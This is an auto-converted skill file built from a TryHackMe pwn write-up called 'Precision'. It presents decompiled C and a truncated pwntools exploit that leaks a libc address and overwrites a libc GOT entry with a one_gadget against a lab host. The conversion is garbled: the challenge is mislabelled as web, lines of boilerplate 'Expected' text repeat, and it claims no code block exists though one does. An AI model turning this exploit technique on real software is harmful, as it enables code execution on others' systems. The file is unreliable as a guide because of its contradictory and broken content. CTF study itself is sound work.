---
id: challenge-precision-8fb6eb
name: Precision
description: > Source: https://www.ztz0.com/writeups/2025/tryhackme-hackfinity-battle/pwn/precision/ [Binary Exploitation](/writeups/2025/tryhackme-hackfinity-battle/pwn) # Precision PointsN/A SolvesN/A > No description. * * * Given a binary `precision` and `libc.so.6` file. int __fastcall __noreturn main(int argc, const char **argv, const char **envp) { void *ptr; // [rsp+8h] [rbp-8h] void *ptra; // [rsp+8h] [rbp-8h] setup(argc, argv, envp); printf("\nCoordinates: %p\n", stdout); ptr = (void *)getint(); write(1, "\nFirst chance: ", 0xFuLL); fread(ptr, 8uLL, 1uLL, stdin); ptra = (void *)getint(); write(1, 
category: web
triggers: [precision, web]
tools: [curl]
artifacts: [.so]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: url-writeups4-2026-12-03-106ff60bbee2
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Precision

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `url-writeups4-2026-12-03-106ff60bbee2.json` (`TECH-9C75081831CE3B80`)
**Source validation:** `imported`

## When to use

- Precision
- web

## Steps

### 1. Bonus

Another solution to call the one gadget without meet the constraints (only works on remote). from pwn import * binary = './precision' context.log_level = 'debug' context.binary = binary e = ELF(binary) # r = process(binary) r = remote('10.10.39.142', 9004) libc = ELF('./libc.so.6') r.recvuntil(b'Coordinates: ') leak = r.recvline().strip() leak = int(leak, 16) log.info(f'Leak: {hex(leak)}') libc_base = leak - libc.symbols['_IO_2_1_stdout_'] log.info(f'Libc base: {hex(libc_base)}') libc.address = libc_base one_gadget = libc_base + 0x10DBCA got = libc_base + (0x7ffff7fac0b8 - 0x7ffff7d93000) r.sendlineafter(b'>> ', str(got).encode()) r.send(p64(one_gadget)) r.sendlineafter(b'>> ', str(got).enco

**Expected:** Section objective confirmed.

### 2. References

* [Code execution with a write primitive on last libc.](https://github.com/nobodyisnobody/docs/tree/6960bfb204f0cfe844d75809412b0f79313f105d/code.execution.on.last.libc) * [code execution inferno](https://github.com/nobodyisnobody/write-ups/tree/main/RCTF.2022/pwn/bfc#code-execution-inferno) **Precision** Flag: **`<REDACTED_FLAG>`**

**Expected:** Section objective confirmed.

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
